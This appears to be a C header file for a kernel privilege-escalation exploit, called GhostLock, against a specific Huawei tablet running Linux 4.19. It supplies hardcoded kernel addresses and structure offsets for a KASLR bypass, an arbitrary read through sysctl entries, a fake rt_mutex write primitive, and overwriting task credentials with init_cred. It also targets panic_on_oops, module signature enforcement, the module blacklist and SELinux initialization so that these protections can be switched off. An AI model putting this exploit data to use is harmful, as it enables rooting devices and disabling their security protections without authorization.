/* GhostLock (CVE-2026-43499) target for GOT-W29, kernel 4.19.157-perf+
 * ALL addresses/offsets measured from boot.elf disassembly (symtab-verified).
 * Device: Huawei GOT-W29, SoC qcom/kona (SM8250), HarmonyOS 4.0/4.2.
 */
#ifndef TARGET_H
#define TARGET_H

/* target profile */
#define KIMAGE_TEXT_BASE 0xffffff8008080000ULL      /* link-time _text */
#define KIMAGE_STEXT_LINK 0xffffff8008081000ULL     /* link-time _stext */

/* KASLR anchors (kimage VAs; runtime = image + kaslr_slide) */
#define SLIDE_LOGGERS_0_1_IMAGE 0xffffff800a5e1e50ULL   /* &loggers[0][1]: the value written */
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE 0xffffff800a978594ULL /* sysctl_bootid[16]: the write target */
#define SLIDE_INIT_TASK_IMAGE 0xffffff800a5ebc00ULL     /* fake waiter task */

/* Read primitive: boot_id's ctl_table entry inside random_table[].
 *   entry base 0xffffff800b4cd728: +0x00 procname = "boot_id" (0xffffff800a88c429),
 *                                  +0x08 data      = &sysctl_bootid
 * Point .data at any address A (pointer-value write) and reading
 * /proc/sys/kernel/random/boot_id returns 16 bytes at A.  The write's
 * rb_erase side effect also stores the .data slot address at A+8.
 * All three values recovered from kernel.elf .rela.dyn (the only
 * R_AARCH64_RELATIVE entry with addend == &sysctl_bootid). */
#define SLIDE_BOOTID_CTL_ENTRY_IMAGE 0xffffff800a6a8ec8ULL
#define SLIDE_BOOTID_CTL_DF_IMAGE 0xffffff800a6a8ed0ULL    /* &entry.data */

/* The next random_table[] entry is /proc/sys/kernel/random/uuid.  Its data
 * pointer starts as NULL and proc_do_uuid() generates data when NULL, so it
 * can serve as a scratch arbitrary-read gateway without touching boot_id. */
#define SLIDE_UUID_CTL_ENTRY_IMAGE 0xffffff800a6a8f08ULL
#define SLIDE_UUID_CTL_DF_IMAGE 0xffffff800a6a8f10ULL      /* &entry.data */

/* empty_zero_page (.bss @0xffffff800b750000): the kernel's shared ZERO page.
   Used as the ownerless fake rt_mutex for the walk.  One *fresh slot* per
   attempt (0x20-byte stride, max 128 slots): the walk leaves
   waiters.root/leftmost in the slot pointing at this attempt's waiter, so a
   slot must never be reused -- the next walk would dereference the previous
   attempt's freed kernel stack and trip BUG_ON(w->lock != lock) in
   rt_mutex_top_waiter() (reproduced in QEMU with --verify-all). */
#define GOT_FAKE_LOCK_BSS_IMAGE 0xffffff800a837000ULL
#define SLIDE_LOCK_STRIDE 0x20ULL
#define SLIDE_LOCK_SLOTS 128

/* rt_mutex_waiter fields (4.19 + CONFIG_HW_FUTEX_PI, 11 words):
   tree@0x00, pi_tree@0x18, task@0x30, lock@0x38, major_prio@0x40,
   major_only@0x44, prio@0x48, deadline@0x50 */
#define WAITER_TREE_ENTRY_OFF 0x0
#define WAITER_PI_TREE_ENTRY_OFF 0x18
#define WAITER_TASK_OFF 0x30
#define WAITER_LOCK_OFF 0x38

/* Endgame anchors (boot.elf disassembly, symtab-verified):
 *   init_cred 0xffffff800b42e9c0: usage=4, uid/gid=0, cap_* = 0x7fffffffff
 *   task_struct: real_cred@0x980, cred@0x988 (getuid/commit_creds show
 *   [sp_el0+0x988]->uid@+4 and commit_creds loads [task+0x980]/[task+0x988])
 *   __schedule 0xffffff8009ca62a8: `mrs x27, sp_el0` at +0x40, x27 never
 *   reassigned (next symbol at +0x1d58) -> perf REGS_INTR slot 27 = current */
#define SLIDE_INIT_CRED_IMAGE 0xffffff800a5fc290ULL
#define SLIDE_SCHEDULE_IMAGE 0xffffff80096dd690ULL
#define SLIDE_SCHEDULE_WIN_START 0x40
#define SLIDE_SCHEDULE_WIN_END 0xc58
#define SLIDE_DO_FUTEX_IMAGE 0xffffff8008191f58ULL
#define SLIDE_SYS_FUTEX_IMAGE 0xffffff8008195900ULL
#define SLIDE_TASK_REAL_CRED_OFF 0x8a8
#define SLIDE_TASK_CRED_OFF 0x8b0
#define SLIDE_TASK_COMM_OFF 0x8b8
#define SLIDE_CRED_UID_OFF 0x04
/* struct cred (4.19, CONFIG_KEYS+CONFIG_SECURITY, no DEBUG_CREDENTIALS):
 * uid@4..fsgid@0x20, securebits@0x24, cap_inheritable@0x28, cap_permitted@0x30,
 * cap_effective@0x38, cap_bset@0x40, cap_ambient@0x48, jit_keyring@0x50,
 * keyrings@0x58..0x70, security@0x78, user@0x80, user_ns@0x88, group_info@0x90 */
#define SLIDE_CRED_CAP_EFFECTIVE_OFF 0x38
#define SLIDE_CRED_SECURITY_OFF 0x78

/* P50-style KSU load prep (see slide_run_ksu_cred_prep):
 *   SLIDE_KSU_CAP_VALUE_IMAGE - .bss tail scratch whose low 21 bits carry
 *     CAP_SYS_MODULE (bit 16) and CAP_DAC_OVERRIDE (bit 1); KASLR slides are
 *     2 MB aligned so the low 21 bits survive canon_addr().
 *   SLIDE_SEC_ZERO_BLOB_IMAGE - 8 zero bytes (osid=0, sid=0) in symbol-free
 *     .bss tail (NOT empty_zero_page: the rb_erase side store writes target
 *     at value+8, which must not poison a page userspace maps). */
#define SLIDE_KSU_CAP_VALUE_IMAGE 0xffffff800ab5c502ULL
#define SLIDE_SEC_ZERO_BLOB_IMAGE 0xffffff800ab5c500ULL

/* Risk reduction: a clobbered overlay can oops; if the device's init set
 * /proc/sys/kernel/panic_on_oops=1 that would reboot mid-run.  Leaf-zero it
 * first (mrx-w09 does the same).  Kernel default here is 0
 * (CONFIG_PANIC_ON_OOPS is not set), but Huawei may flip it at runtime. */
#define SLIDE_PANIC_ON_OOPS_IMAGE 0xffffff800a83ac30ULL

/* CONFIG_MODULE_SIG_FORCE=y: the module loader rejects unsigned modules
 * (errno 126 ENOKEY) while sig_enforce is 1.  Leaf-zero it before insmod. */
#define SLIDE_SIG_ENFORCE_IMAGE 0xffffff800a60ba98ULL

/* init_module() EPERM: may_init_module() also rejects when modules_disabled
 * is 1, and load_module() rejects blacklisted names (module_blacklist is a
 * char * pointer).  Leaf-zero both before the load. */
#define SLIDE_MODULES_DISABLED_IMAGE 0xffffff800a945a50ULL
#define SLIDE_MODULE_BLACKLIST_IMAGE 0xffffff800a945a58ULL

/* SELinux relax (kernel.elf static analysis, see TECHNICAL.md "SELinux"):
 * selinux_state.initialized is at +2; security_compute_av() returns
 * "allowed = 0xffffffff" when it is 0.  The AVC caches old denials, so zero
 * the cache threshold (avc_cache.avc_cache_threshold) to make it self-evict. */
#define SLIDE_SELINUX_STATE_INITIALIZED_IMAGE 0xffffff800ab58002ULL
#define SLIDE_AVC_CACHE_THRESHOLD_IMAGE 0xffffff800a9615a8ULL

/* write-primitive geometry: rb_erase single-left path writes
 *   *(tree.rb_left) = tree.__rb_parent_color
 * (rb_erase.cfi, verified by GDB on kernel.patched). */

#endif
